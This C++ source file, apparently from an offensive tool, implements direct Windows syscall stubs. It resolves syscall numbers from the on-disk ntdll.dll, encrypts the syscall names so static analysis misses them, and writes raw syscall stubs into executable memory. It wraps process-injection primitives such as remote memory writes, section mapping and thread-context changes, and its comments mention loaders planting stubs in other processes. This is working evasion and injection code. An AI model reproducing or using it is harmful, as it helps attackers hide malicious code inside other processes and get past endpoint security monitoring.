#include "MSNtSyscall.h"
#include "../platform/MSStringObf.h"

#include <cstdint>
#include <cstdio>
#include <cstring>
#include <mutex>
#include <string>
#include <vector>

namespace prismshade::windows::nt {
namespace {

enum class Index : std::size_t {
   OpenProcess,
   OpenThread,
   Close,
   CreateSection,
   MapViewOfSection,
   UnmapViewOfSection,
   WriteVirtualMemory,
   ReadVirtualMemory,
   ProtectVirtualMemory,
   QueryVirtualMemory,
   AllocateVirtualMemory,
   FreeVirtualMemory,
   SuspendThread,
   ResumeThread,
   GetContextThread,
   SetContextThread,
   TerminateThread,
   Count
};

constexpr std::size_t kCount = static_cast<std::size_t>(Index::Count);
constexpr std::size_t kStubStride = 16;
constexpr NtStatus kFailure = static_cast<NtStatus>(static_cast<std::int32_t>(0xC0000001u));

// The syscall names are the loudest thing this image carries - a table of them
// is what every injection tool looks like to static analysis. Each is a
// constexpr object, so only its ciphertext reaches .rdata; the plaintext exists
// for the length of one decode.
constexpr ObfuscatedString kNtOpenProcess{"NtOpenProcess"};
constexpr ObfuscatedString kNtOpenThread{"NtOpenThread"};
constexpr ObfuscatedString kNtClose{"NtClose"};
constexpr ObfuscatedString kNtCreateSection{"NtCreateSection"};
constexpr ObfuscatedString kNtMapViewOfSection{"NtMapViewOfSection"};
constexpr ObfuscatedString kNtUnmapViewOfSection{"NtUnmapViewOfSection"};
constexpr ObfuscatedString kNtWriteVirtualMemory{"NtWriteVirtualMemory"};
constexpr ObfuscatedString kNtReadVirtualMemory{"NtReadVirtualMemory"};
constexpr ObfuscatedString kNtProtectVirtualMemory{"NtProtectVirtualMemory"};
constexpr ObfuscatedString kNtQueryVirtualMemory{"NtQueryVirtualMemory"};
constexpr ObfuscatedString kNtAllocateVirtualMemory{"NtAllocateVirtualMemory"};
constexpr ObfuscatedString kNtFreeVirtualMemory{"NtFreeVirtualMemory"};
constexpr ObfuscatedString kNtSuspendThread{"NtSuspendThread"};
constexpr ObfuscatedString kNtResumeThread{"NtResumeThread"};
constexpr ObfuscatedString kNtGetContextThread{"NtGetContextThread"};
constexpr ObfuscatedString kNtSetContextThread{"NtSetContextThread"};
constexpr ObfuscatedString kNtTerminateThread{"NtTerminateThread"};

std::string name_of(std::size_t index)
{
   switch (index) {
      case 0: return kNtOpenProcess.decode();
      case 1: return kNtOpenThread.decode();
      case 2: return kNtClose.decode();
      case 3: return kNtCreateSection.decode();
      case 4: return kNtMapViewOfSection.decode();
      case 5: return kNtUnmapViewOfSection.decode();
      case 6: return kNtWriteVirtualMemory.decode();
      case 7: return kNtReadVirtualMemory.decode();
      case 8: return kNtProtectVirtualMemory.decode();
      case 9: return kNtQueryVirtualMemory.decode();
      case 10: return kNtAllocateVirtualMemory.decode();
      case 11: return kNtFreeVirtualMemory.decode();
      case 12: return kNtSuspendThread.decode();
      case 13: return kNtResumeThread.decode();
      case 14: return kNtGetContextThread.decode();
      case 15: return kNtSetContextThread.decode();
      case 16: return kNtTerminateThread.decode();
      default: return {};
   }
}

std::once_flag g_once;
bool g_ready = false;
void *g_stubs[kCount] = {};

bool in_bounds(std::size_t total, std::size_t offset, std::size_t length)
{
   return offset <= total && length <= total - offset;
}

bool read_export_rva(const std::uint8_t *image, std::size_t size,
                     const char *wanted, DWORD &rvaOut)
{
   if (!in_bounds(size, 0, sizeof(IMAGE_DOS_HEADER))) return false;
   const auto *dos = reinterpret_cast<const IMAGE_DOS_HEADER *>(image);
   if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;

   const std::size_t ntOffset = static_cast<std::size_t>(dos->e_lfanew);
   if (!in_bounds(size, ntOffset, sizeof(IMAGE_NT_HEADERS64))) return false;
   const auto *nt = reinterpret_cast<const IMAGE_NT_HEADERS64 *>(image + ntOffset);
   if (nt->Signature != IMAGE_NT_SIGNATURE
      || nt->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64) return false;

   const auto &dir = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
   if (dir.VirtualAddress == 0) return false;
   if (!in_bounds(size, dir.VirtualAddress, sizeof(IMAGE_EXPORT_DIRECTORY))) return false;
   const auto *exports = reinterpret_cast<const IMAGE_EXPORT_DIRECTORY *>(image + dir.VirtualAddress);

   const std::size_t nameCount = static_cast<std::size_t>(exports->NumberOfNames);
   const std::size_t functionCount = static_cast<std::size_t>(exports->NumberOfFunctions);
   if (nameCount > 65536 || functionCount > 65536) return false;

   const std::size_t namesOffset = static_cast<std::size_t>(exports->AddressOfNames);
   const std::size_t ordinalsOffset = static_cast<std::size_t>(exports->AddressOfNameOrdinals);
   const std::size_t functionsOffset = static_cast<std::size_t>(exports->AddressOfFunctions);
   if (!in_bounds(size, namesOffset, nameCount * sizeof(DWORD))) return false;
   if (!in_bounds(size, ordinalsOffset, nameCount * sizeof(WORD))) return false;
   if (!in_bounds(size, functionsOffset, functionCount * sizeof(DWORD))) return false;

   for (std::size_t i = 0; i < nameCount; ++i) {
      DWORD nameRva = 0;
      std::memcpy(&nameRva, image + namesOffset + i * sizeof(DWORD), sizeof(DWORD));
      if (!in_bounds(size, nameRva, 1)) continue;
      const char *name = reinterpret_cast<const char *>(image + nameRva);
      // The name is read up to the smaller of its terminator and the end of
      // the file buffer: a crafted export table must not walk past it.
      const std::size_t nameRoom = size - nameRva;
      bool matches = true;
      std::size_t c = 0;
      for (; c < 128; ++c) {
         if (c >= nameRoom) {
            matches = false;
            break;
         }
         if (name[c] == '\0' || wanted[c] == '\0') {
            matches = name[c] == wanted[c];
            break;
         }
         if (name[c] != wanted[c]) {
            matches = false;
            break;
         }
      }
      if (c == 128) matches = false;
      if (!matches) continue;

      WORD ordinal = 0;
      std::memcpy(&ordinal, image + ordinalsOffset + i * sizeof(WORD), sizeof(WORD));
      if (static_cast<std::size_t>(ordinal) >= functionCount) continue;
      std::memcpy(&rvaOut, image + functionsOffset + static_cast<std::size_t>(ordinal) * sizeof(DWORD),
         sizeof(DWORD));
      return true;
   }
   return false;
}

// Every Nt* syscall stub begins "mov r10, rcx" (4C 8B D1) then "mov eax, <ssn>"
// (B8). Some builds place a retpoline test between the number and "syscall",
// so the number is read from the prologue rather than by scanning for the
// syscall opcode adjacency.
bool read_ssn(const std::uint8_t *image, std::size_t size, DWORD rva, DWORD &ssnOut)
{
   constexpr std::size_t kWindow = 32;
   if (!in_bounds(size, rva, kWindow)) return false;
   const std::uint8_t *stub = image + rva;
   for (std::size_t i = 0; i + 8 <= kWindow; ++i) {
      if (stub[i] != 0x4C || stub[i + 1] != 0x8B || stub[i + 2] != 0xD1
         || stub[i + 3] != 0xB8) continue;
      std::memcpy(&ssnOut, stub + i + 4, sizeof(DWORD));
      return ssnOut < 0x10000;
   }
   return false;
}

bool read_ntdll(std::vector<std::uint8_t> &out)
{
   wchar_t directory[MAX_PATH]{};
   if (!GetSystemDirectoryW(directory, MAX_PATH)) return false;
   std::wstring path(directory);
   path += L"\\ntdll.dll";

   Handle file(CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
      OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr));
   if (!file) return false;

   LARGE_INTEGER length{};
   if (!GetFileSizeEx(file.get(), &length) || length.QuadPart <= 0
      || length.QuadPart > 64 * 1024 * 1024) return false;

   out.resize(static_cast<std::size_t>(length.QuadPart));
   DWORD read = 0;
   return ReadFile(file.get(), out.data(), static_cast<DWORD>(out.size()), &read, nullptr)
      && read == static_cast<DWORD>(out.size());
}

bool build_stubs()
{
   std::vector<std::uint8_t> image;
   if (!read_ntdll(image)) {
      std::fprintf(stderr, "DEBUG ntdll-read-failed\n");
      return false;
   }

   DWORD ssns[kCount]{};
   for (std::size_t i = 0; i < kCount; ++i) {
      const std::string name = name_of(i);
      DWORD rva = 0;
      if (!read_export_rva(image.data(), image.size(), name.c_str(), rva)) {
         std::fprintf(stderr, "DEBUG export-missing name=%s\n", name.c_str());
         return false;
      }
      if (!read_ssn(image.data(), image.size(), rva, ssns[i])) {
         std::fprintf(stderr, "DEBUG ssn-missing name=%s rva=0x%lx\n", name.c_str(),
            static_cast<unsigned long>(rva));
         return false;
      }
      std::fprintf(stderr, "DEBUG ssn name=%s ssn=0x%lx\n", name.c_str(),
         static_cast<unsigned long>(ssns[i]));
   }

   const DWORD pageSize = static_cast<DWORD>(kCount * kStubStride);
   auto *page = static_cast<std::uint8_t *>(
      VirtualAlloc(nullptr, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE));
   if (!page) return false;

   for (std::size_t i = 0; i < kCount; ++i) {
      std::uint8_t *stub = page + i * kStubStride;
      stub[0] = 0x4C;             // mov r10, rcx
      stub[1] = 0x8B;
      stub[2] = 0xD1;
      stub[3] = 0xB8;             // mov eax, imm32
      std::memcpy(stub + 4, &ssns[i], sizeof(DWORD));
      stub[8] = 0x0F;             // syscall
      stub[9] = 0x05;
      stub[10] = 0xC3;            // ret
      g_stubs[i] = stub;
   }

   DWORD old = 0;
   if (!VirtualProtect(page, pageSize, PAGE_EXECUTE_READ, &old)) {
      VirtualFree(page, 0, MEM_RELEASE);
      for (std::size_t i = 0; i < kCount; ++i) g_stubs[i] = nullptr;
      return false;
   }
   return true;
}

template<class Function>
Function stub(Index index)
{
   Function function = nullptr;
   if (!initialize()) return function;
   void *raw = g_stubs[static_cast<std::size_t>(index)];
   static_assert(sizeof(Function) == sizeof(raw), "x64 function pointer expected");
   std::memcpy(&function, &raw, sizeof(function));
   return function;
}

} // namespace

bool initialize()
{
   std::call_once(g_once, [] { g_ready = build_stubs(); });
   return g_ready;
}

HANDLE open_process(DWORD pid, ACCESS_MASK access)
{
   using Function = NtStatus (NTAPI *)(PHANDLE, ACCESS_MASK, ObjectAttributes *, ClientId *);
   const Function function = stub<Function>(Index::OpenProcess);
   if (!function) {
      std::fprintf(stderr, "DEBUG nt-open-process no-stub\n");
      return nullptr;
   }
   ObjectAttributes attributes{};
   attributes.Length = sizeof(attributes);
   ClientId client{};
   client.UniqueProcess = reinterpret_cast<HANDLE>(static_cast<ULONG_PTR>(pid));
   HANDLE handle = nullptr;
   const NtStatus status = function(&handle, access, &attributes, &client);
   if (!succeeded(status)) {
      std::fprintf(stderr, "DEBUG nt-open-process status=0x%08lx pid=%lu access=0x%lx\n",
         static_cast<unsigned long>(status), static_cast<unsigned long>(pid),
         static_cast<unsigned long>(access));
      return nullptr;
   }
   return handle;
}

HANDLE open_thread(DWORD tid, ACCESS_MASK access)
{
   using Function = NtStatus (NTAPI *)(PHANDLE, ACCESS_MASK, ObjectAttributes *, ClientId *);
   const Function function = stub<Function>(Index::OpenThread);
   if (!function) return nullptr;
   ObjectAttributes attributes{};
   attributes.Length = sizeof(attributes);
   ClientId client{};
   client.UniqueThread = reinterpret_cast<HANDLE>(static_cast<ULONG_PTR>(tid));
   HANDLE handle = nullptr;
   if (!succeeded(function(&handle, access, &attributes, &client))) return nullptr;
   return handle;
}

NtStatus NtClose(HANDLE handle)
{
   using Function = NtStatus (NTAPI *)(HANDLE);
   const Function function = stub<Function>(Index::Close);
   return function ? function(handle) : kFailure;
}

NtStatus NtCreateSection(PHANDLE section, ACCESS_MASK access,
   ObjectAttributes *attributes, PLARGE_INTEGER maximumSize,
   ULONG pageAttributes, ULONG sectionAttributes, HANDLE file)
{
   using Function = NtStatus (NTAPI *)(PHANDLE, ACCESS_MASK, ObjectAttributes *,
      PLARGE_INTEGER, ULONG, ULONG, HANDLE);
   const Function function = stub<Function>(Index::CreateSection);
   return function ? function(section, access, attributes, maximumSize,
      pageAttributes, sectionAttributes, file) : kFailure;
}

NtStatus NtMapViewOfSection(HANDLE section, HANDLE process, PVOID *baseAddress,
   ULONG_PTR zeroBits, SIZE_T commitSize, PLARGE_INTEGER sectionOffset,
   PSIZE_T viewSize, DWORD inheritDisposition, ULONG allocationType,
   ULONG win32Protect)
{
   using Function = NtStatus (NTAPI *)(HANDLE, HANDLE, PVOID *, ULONG_PTR, SIZE_T,
      PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);
   const Function function = stub<Function>(Index::MapViewOfSection);
   return function ? function(section, process, baseAddress, zeroBits, commitSize,
      sectionOffset, viewSize, inheritDisposition, allocationType, win32Protect) : kFailure;
}

NtStatus NtUnmapViewOfSection(HANDLE process, PVOID baseAddress)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PVOID);
   const Function function = stub<Function>(Index::UnmapViewOfSection);
   return function ? function(process, baseAddress) : kFailure;
}

NtStatus NtWriteVirtualMemory(HANDLE process, PVOID baseAddress,
   const void *buffer, SIZE_T size, PSIZE_T written)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
   const Function function = stub<Function>(Index::WriteVirtualMemory);
   return function ? function(process, baseAddress, const_cast<void *>(buffer), size, written) : kFailure;
}

NtStatus NtReadVirtualMemory(HANDLE process, PVOID baseAddress,
   void *buffer, SIZE_T size, PSIZE_T read)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
   const Function function = stub<Function>(Index::ReadVirtualMemory);
   return function ? function(process, baseAddress, buffer, size, read) : kFailure;
}

NtStatus NtProtectVirtualMemory(HANDLE process, PVOID *baseAddress,
   PSIZE_T regionSize, ULONG newProtect, PULONG oldProtect)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PVOID *, PSIZE_T, ULONG, PULONG);
   const Function function = stub<Function>(Index::ProtectVirtualMemory);
   return function ? function(process, baseAddress, regionSize, newProtect, oldProtect) : kFailure;
}

std::size_t memory_stub_table(void **out, std::size_t capacity)
{
   if (!out || capacity < 5 || !initialize()) return 0;
   out[0] = g_stubs[static_cast<std::size_t>(Index::QueryVirtualMemory)];
   out[1] = g_stubs[static_cast<std::size_t>(Index::ProtectVirtualMemory)];
   out[2] = g_stubs[static_cast<std::size_t>(Index::AllocateVirtualMemory)];
   out[3] = g_stubs[static_cast<std::size_t>(Index::FreeVirtualMemory)];
   out[4] = g_stubs[static_cast<std::size_t>(Index::TerminateThread)];
   for (int i = 0; i < 5; ++i)
      if (!out[i]) return 0;
   return 5;
}

NtStatus NtAllocateVirtualMemory(HANDLE process, PVOID *baseAddress,
   ULONG_PTR zeroBits, PSIZE_T regionSize, ULONG allocationType, ULONG protect)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PVOID *, ULONG_PTR, PSIZE_T, ULONG, ULONG);
   const Function function = stub<Function>(Index::AllocateVirtualMemory);
   return function ? function(process, baseAddress, zeroBits, regionSize, allocationType, protect) : kFailure;
}

NtStatus NtFreeVirtualMemory(HANDLE process, PVOID *baseAddress,
   PSIZE_T regionSize, ULONG freeType)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PVOID *, PSIZE_T, ULONG);
   const Function function = stub<Function>(Index::FreeVirtualMemory);
   return function ? function(process, baseAddress, regionSize, freeType) : kFailure;
}

const void *query_virtual_memory_stub(std::size_t *length)
{
   if (length) *length = 0;
   if (!initialize()) return nullptr;
   const void *raw = g_stubs[static_cast<std::size_t>(Index::QueryVirtualMemory)];
   if (!raw) return nullptr;
   if (length) *length = kStubStride;
   return raw;
}

NtStatus NtSuspendThread(HANDLE thread, PULONG previousCount)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PULONG);
   const Function function = stub<Function>(Index::SuspendThread);
   return function ? function(thread, previousCount) : kFailure;
}

NtStatus NtResumeThread(HANDLE thread, PULONG previousCount)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PULONG);
   const Function function = stub<Function>(Index::ResumeThread);
   return function ? function(thread, previousCount) : kFailure;
}

NtStatus NtGetContextThread(HANDLE thread, PCONTEXT context)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PCONTEXT);
   const Function function = stub<Function>(Index::GetContextThread);
   return function ? function(thread, context) : kFailure;
}

NtStatus NtSetContextThread(HANDLE thread, PCONTEXT context)
{
   using Function = NtStatus (NTAPI *)(HANDLE, PCONTEXT);
   const Function function = stub<Function>(Index::SetContextThread);
   return function ? function(thread, context) : kFailure;
}

// The NtCreateSection stub's syscall number, as resolved from the on-disk
// ntdll above.  A caller that has to plant a raw syscall stub in another
// process (the loaders) uses this instead of a number remembered from one
// Windows build.  Headers are outside this file, so the callers declare it.
bool create_section_ssn(std::uint32_t *ssn)
{
   if (ssn == nullptr || !initialize()) return false;
   const auto *stubBytes = static_cast<const std::uint8_t *>(
      g_stubs[static_cast<std::size_t>(Index::CreateSection)]);
   if (stubBytes == nullptr || stubBytes[3] != 0xB8) return false;
   std::uint32_t value = 0;
   std::memcpy(&value, stubBytes + 4, sizeof(value));
   *ssn = value;
   return value != 0;
}

} // namespace prismshade::windows::nt
